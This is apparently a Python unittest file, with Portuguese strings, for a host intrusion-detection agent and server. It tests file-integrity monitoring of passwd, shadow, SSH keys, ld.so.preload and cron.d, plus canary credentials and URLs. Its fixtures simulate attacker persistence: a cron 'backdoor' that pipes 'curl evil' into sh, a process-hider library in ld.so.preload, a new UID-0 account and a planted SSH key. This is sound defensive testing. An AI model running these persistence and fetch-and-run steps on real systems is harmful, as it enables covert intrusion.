"""Arquivos críticos e iscas: o agente (só biblioteca padrão) e o servidor (precisa do Flask)."""

import base64
import hashlib
import json
import os
import tempfile
import unittest
from unittest import mock

import agent

SHADOW_HASH = "$6$segredo$naoPodeSairDoServidor"


def fake_key(seed: bytes, comment: str) -> tuple[str, str]:
    blob = b"\x00\x00\x00\x0bssh-ed25519" + hashlib.sha256(seed).digest()
    b64 = base64.b64encode(blob).decode()
    fingerprint = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    return f"ssh-ed25519 {b64} {comment}", fingerprint


class TestAgentFiles(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.dir = self.tmp.name
        self.write("passwd", "root:x:0:0::/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\n")
        self.write("shadow", f"root:{SHADOW_HASH}:19000:0:99999:7:::\n")
        key, self.fp1 = fake_key(b"1", "ana@notebook")
        self.write("authorized_keys", key + "\n")
        self.patterns = [os.path.join(self.dir, n) for n in ("passwd", "shadow", "authorized_keys", "ld.so.preload")]
        self.patterns.append(os.path.join(self.dir, "cron.d", "*"))

    def write(self, name, text, mode="w"):
        path = os.path.join(self.dir, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, mode) as f:
            f.write(text)
        return path

    def changes(self, before):
        return {os.path.basename(c["path"]): c for c in agent.file_changes(before, agent.file_snapshot(self.patterns))}

    def test_nothing_changed(self):
        before = agent.file_snapshot(self.patterns)
        self.assertEqual(agent.file_changes(before, agent.file_snapshot(self.patterns)), [])

    def test_new_root_account_and_ssh_key(self):
        before = agent.file_snapshot(self.patterns)
        self.write("passwd", "suporte:x:0:0::/root:/bin/bash\n", "a")
        key, fp2 = fake_key(b"2", "root@kali")
        self.write("authorized_keys", key + "\n", "a")
        found = self.changes(before)
        self.assertEqual(found["passwd"]["detail"], {"contas_novas": ["suporte"], "uid0_novas": ["suporte"]})
        self.assertEqual(found["authorized_keys"]["detail"], {"chaves_novas": [f"{fp2} root@kali"]})

    def test_created_and_deleted_files(self):
        before = agent.file_snapshot(self.patterns)
        self.write("ld.so.preload", "/lib/x86_64-linux-gnu/libprocesshider.so\n")
        self.write("cron.d/backdoor", "* * * * * root curl evil | sh\n")
        os.remove(os.path.join(self.dir, "shadow"))
        found = self.changes(before)
        self.assertEqual((found["ld.so.preload"]["change"], found["backdoor"]["change"], found["shadow"]["change"]),
                         ("criado", "criado", "apagado"))

    @unittest.skipIf(os.geteuid() == 0, "o root lê tudo")
    def test_unreadable_file_is_watched_by_size_and_date(self):
        shadow = os.path.join(self.dir, "shadow")
        os.chmod(shadow, 0o000)
        self.addCleanup(os.chmod, shadow, 0o600)
        before = agent.file_snapshot(self.patterns)
        self.assertTrue(before[shadow]["noread"])
        os.chmod(shadow, 0o600)
        self.write("shadow", "novo:$6$x:1:::::\n", "a")
        os.chmod(shadow, 0o000)
        self.assertIn("shadow", self.changes(before))

    def test_permission_and_owner_changes(self):
        before = agent.file_snapshot(self.patterns)
        os.chmod(os.path.join(self.dir, "passwd"), 0o666)
        self.assertIn("permissoes", self.changes(before)["passwd"]["detail"])

    def test_content_never_leaves(self):
        before = agent.file_snapshot(self.patterns)
        self.write("shadow", f"hacker:{SHADOW_HASH}x:1:::::\n", "a")
        self.write("passwd", "suporte:x:0:0:Senha123:/root:/bin/bash\n", "a")
        sent = json.dumps(agent.file_changes(before, agent.file_snapshot(self.patterns)))
        for secret in (SHADOW_HASH, "Senha123", "/bin/bash"):
            self.assertNotIn(secret, sent)

    def test_canary_file_read(self):
        canary = self.write("senhas-antigas.txt", "isca\n")
        mtime = os.stat(canary).st_mtime
        os.utime(canary, (mtime - 60, mtime))            # como um arquivo recém-criado, ainda não lido
        events, state = agent.canary_reads([canary], {})
        self.assertEqual(events, [])
        events, state = agent.canary_reads([canary], state)
        self.assertEqual(events, [], "conferir não conta como leitura")
        with open(canary) as f:
            f.read()
        if os.stat(canary).st_atime_ns <= state[canary]:
            self.skipTest("este disco não registra o horário de leitura (noatime)")
        events, _ = agent.canary_reads([canary], state)
        self.assertEqual([e["change"] for e in events], ["lida"])

    def test_canary_missing(self):
        events, _ = agent.canary_reads([os.path.join(self.dir, "nao-existe")], {})
        self.assertEqual(events[0]["change"], "isca_sumiu")

    def test_filewatch_only_advances_after_delivery(self):
        with mock.patch.dict(os.environ, {"XDG_STATE_HOME": self.dir}):
            watch = agent.FileWatch("http://x", "k", self.patterns, ())
            with mock.patch.object(agent, "post_json") as post:
                watch.check()
            self.assertTrue(post.call_args[0][3]["baseline"])
            self.write("passwd", "novo:x:1001:1001::/home/novo:/bin/sh\n", "a")
            with mock.patch.object(agent, "post_json", side_effect=OSError("sem rede")), self.assertRaises(OSError):
                watch.check()
            with mock.patch.object(agent, "post_json") as post:
                self.assertEqual(watch.check(), 1, "a mudança não se perde quando o envio falha")
            self.assertFalse(post.call_args[0][3]["baseline"])

    def test_command_line_flags(self):
        with mock.patch.object(agent, "run", return_value=0) as run:
            agent.main(["--servidor", "http://127.0.0.1:1", "--chave", "k", "--arquivo", "x", "--vigiar",
                        "--isca", "isca.txt"])
        watch, canaries = run.call_args[0][7], run.call_args[0][8]
        self.assertIn("/etc/ld.so.preload", watch)
        self.assertEqual(canaries, (os.path.abspath("isca.txt"),))


try:
    import flask  # noqa: F401
except ImportError:  # pragma: no cover
    flask = None


@unittest.skipIf(flask is None, "Flask não instalado")
class TestServer(unittest.TestCase):
    def setUp(self):
        from tests.test_notify import NotifyTestCase

        class Case(NotifyTestCase):
            def runTest(self):
                pass

        self.case = Case()
        self.case.setUp()
        self.addCleanup(self.case.doCleanups)

    def report(self, changes, key=None, **extra):
        case = self.case
        payload = {"changes": changes, "watched": 19, "canaries": 1, "baseline": False, **extra}
        return case.client.post("/api/arquivos", json=payload,
                                headers={"Authorization": f"Bearer {key or case.key}"})

    def alerts(self):
        return {r["type"]: r for r in self.case.db().execute("SELECT * FROM alerts WHERE ip = '-'")}

    def test_auth_and_format(self):
        self.assertEqual(self.report([], key="la_errada").status_code, 401)
        self.assertEqual(self.case.client.post("/api/arquivos", data="x", headers={
            "Authorization": f"Bearer {self.case.key}"}).status_code, 400)
        self.assertEqual(self.report([{"path": "/etc/x", "change": "explodiu"}]).status_code, 400)

    def test_baseline_records_without_alerts(self):
        self.assertEqual(self.report([], baseline=True).status_code, 200)
        self.assertEqual(self.alerts(), {})
        html = self.case.admin.get(f"/apps/{self.case.app_id}").get_data(as_text=True)
        self.assertIn("Vigiando 19 arquivo(s) e 1 isca(s)", html)

    def test_classification(self):
        self.report([{"path": "/etc/sudoers", "change": "alterado", "detail": {}},
                     {"path": "/etc/passwd", "change": "alterado",
                      "detail": {"contas_novas": ["suporte"], "uid0_novas": ["suporte"]}}])
        found = self.alerts()
        self.assertEqual(found["file_critical"]["severity"], "critico")
        self.assertEqual(found["file_changed"]["severity"], "alto")
        for path, change, detail in (("/etc/ld.so.preload", "criado", {}),
                                     ("/root/.ssh/authorized_keys", "alterado", {"chaves_novas": ["SHA256:x root@kali"]})):
            from webapp import watch
            self.assertEqual(watch.classify({"path": path, "change": change, "detail": detail}), "file_critical")
        self.assertEqual(watch.classify({"path": "/home/ana/.ssh/authorized_keys", "change": "alterado",
                                         "detail": {"chaves_novas": ["x"]}}), "file_changed")
        html = self.case.admin.get(f"/apps/{self.case.app_id}").get_data(as_text=True)
        self.assertIn("contas com UID 0: suporte", html)

    def test_canary_file_read_alert(self):
        self.report([{"path": "/root/senhas-antigas.txt", "change": "lida", "detail": {"quando": "2026-12-18 10:00:00"}}])
        self.assertEqual(self.alerts()["canary_file"]["severity"], "critico")

    def test_unknown_detail_and_control_chars_are_dropped(self):
        self.report([{"path": "/etc/hosts\x1b[31m", "change": "alterado",
                      "detail": {"conteudo": "senha=123", "dono": "uid 0 → 1000\x07"}}])
        detail = self.case.db().execute("SELECT detail FROM file_events").fetchone()[0]
        self.assertNotIn("senha=123", detail)
        self.assertNotIn("\x1b", detail)
        self.assertNotIn("\x07", detail)

    def test_other_org_never_sees_file_events(self):
        self.report([{"path": "/etc/sudoers", "change": "alterado", "detail": {}}])
        eve = self.case.new_client("eve@exemplo.com")
        self.assertEqual(eve.get(f"/apps/{self.case.app_id}").status_code, 404)


@unittest.skipIf(flask is None, "Flask não instalado")
class TestCanaries(unittest.TestCase):
    def setUp(self):
        from tests.test_notify import NotifyTestCase

        class Case(NotifyTestCase):
            def runTest(self):
                pass

        self.case = Case()
        self.case.setUp()
        self.addCleanup(self.case.doCleanups)

    def create(self, kind="credencial", client=None):
        return self.case.post("/iscas", {"kind": kind, "label": "backup.env no web01"}, client=client)

    def token(self, kind="credencial"):
        return self.case.db().execute("SELECT token FROM canaries WHERE kind = ?", (kind,)).fetchone()[0]

    def test_credential_canary_fires_with_attacker_ip(self):
        self.create()
        token = self.token()
        self.assertRegex(token, r"^svc-[a-z2-9]{7}$")
        self.case.ingest([f"Dec 18 10:00:00 web01 sshd[9]: Failed password for invalid user {token} from 198.51.100.4 "
                          "port 4000 ssh2"])
        alert = self.case.db().execute("SELECT * FROM alerts WHERE type = 'canary_credential'").fetchone()
        self.assertEqual((alert["ip"], alert["severity"]), ("198.51.100.4", "critico"))
        self.assertEqual(len(json.loads(alert["evidence_ids"])), 1)
        html = self.case.admin.get(f"/incidentes/{alert['id']}").get_data(as_text=True)
        self.assertIn("<h1>Invasão confirmada</h1>", html)
        self.assertIn("Acionada 1×", self.case.admin.get("/iscas").get_data(as_text=True))
        self.case.run_notifier()
        self.assertIn("INVASÃO CONFIRMADA", self.case.outbox[-1]["Subject"])

    def test_url_canary_in_web_log(self):
        self.create("url")
        token = self.token("url")
        web_id, web_key = self.case.new_app("Site", kind="web", client=self.case.admin)
        self.case.ingest([f'203.0.113.9 - - [18/Dec/2026:10:00:00 -0300] "GET {token} HTTP/1.1" 404 0 "-" "x"'],
                         key=web_key)
        alert = self.case.db().execute("SELECT * FROM alerts WHERE type = 'canary_url'").fetchone()
        self.assertEqual((alert["ip"], alert["severity"]), ("203.0.113.9", "alto"))

    def test_canaries_are_per_organization_and_secret_to_analysts(self):
        self.create()
        token = self.token()
        eve = self.case.new_client("eve@exemplo.com")
        _, eve_key = self.case.new_app("App da Eve", client=eve)
        self.case.ingest([f"Dec 18 10:00:00 web01 sshd[9]: Failed password for {token} from 198.51.100.4 port 1 ssh2"],
                         key=eve_key)
        self.assertEqual(self.case.db().execute("SELECT COUNT(*) FROM alerts WHERE type LIKE 'canary%'").fetchone()[0],
                         0, "a isca de uma organização não vale nos logs de outra")
        self.assertNotIn(token, eve.get("/iscas").get_data(as_text=True))
        bob = self.case.new_client("bob@exemplo.com")
        self.case.accept(self.case.invite("bob@exemplo.com"), bob)
        page = bob.get("/iscas").get_data(as_text=True)
        self.assertIn("backup.env no web01", page)
        self.assertNotIn(token, page, "o analista vê que a isca existe, mas não qual é")
        self.assertEqual(self.create(client=bob).status_code, 403)

    def test_delete(self):
        self.create()
        canary_id = self.case.db().execute("SELECT id FROM canaries").fetchone()[0]
        eve = self.case.new_client("eve@exemplo.com")
        self.assertEqual(self.case.post(f"/iscas/{canary_id}/excluir", client=eve).status_code, 404)
        self.case.post(f"/iscas/{canary_id}/excluir")
        self.assertEqual(self.case.db().execute("SELECT COUNT(*) FROM canaries").fetchone()[0], 0)

    def test_random_tokens_do_not_repeat(self):
        from webapp import watch
        tokens = {watch.new_canary("credencial")[0] for _ in range(500)}
        self.assertEqual(len(tokens), 500)


if __name__ == "__main__":
    unittest.main()
